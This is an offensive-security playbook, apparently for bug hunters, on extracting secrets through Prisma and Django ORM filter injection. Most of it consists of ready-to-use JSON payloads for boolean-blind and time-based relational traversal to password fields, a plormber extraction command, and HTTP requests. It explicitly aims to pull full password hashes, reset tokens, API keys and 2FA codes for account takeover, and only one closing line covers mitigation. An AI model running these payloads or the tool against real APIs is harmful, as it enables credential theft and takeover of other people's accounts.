# Prisma ORM Time-Based Relational Filtering Attacks

## Overview

Prisma (Node.js ORM) filter syntax gives attackers more SQL control than ORMs like Django. App passing user input directly to Prisma's `where` → attackers traverse relations and extract sensitive fields via boolean-blind/time-based blind — no raw SQL needed. Affects any version when filter params exposed.

## Indicators of Vulnerability

- API accepts JSON filter objects (`{"filter": {...}}`)
- Nested relation traversal returns no errors — adding `.employees.some.password` produces valid response, not 400
- Different `startsWith` values → different result counts/sizes (boolean feedback)
- Prisma error messages: `PrismaClientValidationError`
- Node.js + Prisma (response headers/error msgs/fingerprinting)

## Exploitation

### 1. Identify Vulnerable Filter Pattern

```javascript
// Vulnerable: user controls entire filter object
app.get('/users', async (req) => {
  const users = await prisma.user.findMany({
    where: req.body.filter  // no field allowlist
  });
  return users;
});
```

### 2. Boolean-Blind Relational Filtering

```json
{
  "filter": {
    "departments": {
      "some": {
        "employees": {
          "some": {
            "password": {
              "startsWith": "a"
            }
          }
        }
      }
    }
  }
}
```
Iterate `startsWith` per char (a-z, 0-9, special) → enumerate hash of any user reachable via relation graph.

### 3. Many-to-Many Traversal

```json
{
  "filter": {
    "articles": {
      "some": {
        "createdBy": {
          "password": {
            "startsWith": "a"
          }
        }
      }
    }
  }
}
```

### 4. Time-Based Exploitation (No Boolean Feedback)

Prisma `_count` aggregation = expensive queries:

```json
{
  "filter": {
    "articles": {
      "_count": {
        "gt": 999999
      }
    }
  }
}
```

PostgreSQL planner timing payload — `_count` runs only when `startsWith` TRUE:

```json
{
  "filter": {
    "departments": {
      "some": {
        "employees": {
          "some": {
            "AND": [
              {"password": {"startsWith": "TARGET_CHAR"}},
              {"articles": {"_count": {"gt": 0}}}
            ]
          }
        }
      }
    }
  }
}
```
`startsWith` TRUE → `_count` subquery runs → delay. FALSE → planner short-circuits → fast.

### 5. Automated Extraction via plormber

```bash
pip install plormber

plormber \
  --url http://target.example.com/api/articles \
  --method GET \
  --filter-key "filter" \
  --orm prisma \
  --model User \
  --target-field password \
  --relation articles.some.createdBy \
  --threshold 0.3

# Also supports Django:
plormber --orm django --url http://target.example.com/api/ --target-field password
```

## Example Requests

```http
POST /api/v1/articles HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "filter": {
    "createdBy": {
      "password": {
        "startsWith": "a"
      }
    }
  }
}
# Count/result varies with startsWith → boolean-blind confirmed
```

Django equivalent:
```
GET /api/v1/users/?filter[password__startswith]=a HTTP/1.1
# → WHERE password LIKE 'a%'
```

Key Django operators: `__startswith`, `__regex`, `__in`, `__gt`/`__lt`, `__icontains`

## Validation

**CONFIRM:** Two `startsWith` probes with different chars, compare size/timing.

**EXPLOIT:** `plormber` or manual iteration to extract full hash, reset token, or API key.

**What this enables:**
- Password hashes → offline cracking
- Reset tokens → ATO without password
- API keys, secrets, 2FA backup codes
- Email/internal ID enum across related models

## Key Takeaways

- ORMs passing user-controlled filter objects expose full ORM filtering syntax — relational traversal, aggregation. Not raw SQLi but equivalent effect
- Any endpoint accepting structured filter objects: Node.js/Prisma, DRF with `django-filter`, Rails+Ransack
- P1 if hashes/reset tokens/secrets extractable. P3 for non-sensitive metadata
- Mitigation: explicit allowlists for fields/relations in user filters; never raw input to ORM
